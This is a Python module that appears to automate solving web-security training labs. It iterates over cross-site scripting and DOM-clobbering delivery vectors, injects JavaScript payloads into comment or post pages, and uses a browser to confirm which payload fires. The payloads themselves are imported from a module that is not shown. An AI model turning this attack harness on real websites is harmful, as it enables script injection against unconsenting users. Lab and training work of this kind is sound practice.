from __future__ import annotations

import argparse
import sys
from collections.abc import Iterator
from dataclasses import dataclass

from ..browser import launch
from ..client import base_parser, origin
from . import vectors


@dataclass
class Hit:
    vector: str
    payload: str
    url: str


def arg_parser() -> argparse.ArgumentParser:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("exploit", nargs="?", help="exploit server URL (unused by clobber-anchor)")
    ap.add_argument("--vector", choices=[v.name for v in vectors.CANDIDATES])
    ap.add_argument("--payload", metavar="RAW", help="exact message/comment/body fragment to deliver; {js} is replaced by --js")
    ap.add_argument("--js", default=vectors.PRINT)
    ap.add_argument("--path", default="/post?postId=1", help="page the vector acts on (comment post / cookie source)")
    ap.add_argument("--no-deliver", action="store_true")
    ap.add_argument("--wait", type=float, default=2.5)
    ap.add_argument("--headful", action="store_true")
    return ap


def _vectors(name: str | None) -> list[vectors.Vector]:
    if name is None:
        return vectors.CANDIDATES
    return [vectors.BY_NAME[name]]


def _payloads(args: argparse.Namespace) -> Iterator[tuple[vectors.Vector, str]]:
    for vector in _vectors(args.vector):
        if args.payload is not None:
            yield vector, args.payload.replace("{js}", args.js)
        else:
            yield vector, vector.build(args.js)


def solve(args: argparse.Namespace) -> Hit | None:
    if args.payload is not None and args.vector is None:
        sys.exit("--payload needs --vector (which delivery to use)")
    lab = origin(args.url)
    env = vectors.Env(
        session=args.session,
        lab=lab,
        exploit=origin(args.exploit) if args.exploit else None,
        path=args.path,
        deliver=not args.no_deliver,
    )
    with launch(lab, session=args.session, headless=not args.headful) as browser:
        for vector, payload in _payloads(args):
            url = vector.deliver(env, payload)
            if browser.fired(url, wait=args.wait):
                return Hit(vector.name, payload, url)
    return None


def report(hit: Hit | None) -> None:
    if hit is None:
        sys.exit("no payload fired; check --vector / --path")
    print("vector: ", hit.vector)
    print("payload:", hit.payload)
    print("url:    ", hit.url)


def main() -> None:
    report(solve(arg_parser().parse_args()))


if __name__ == "__main__":
    main()
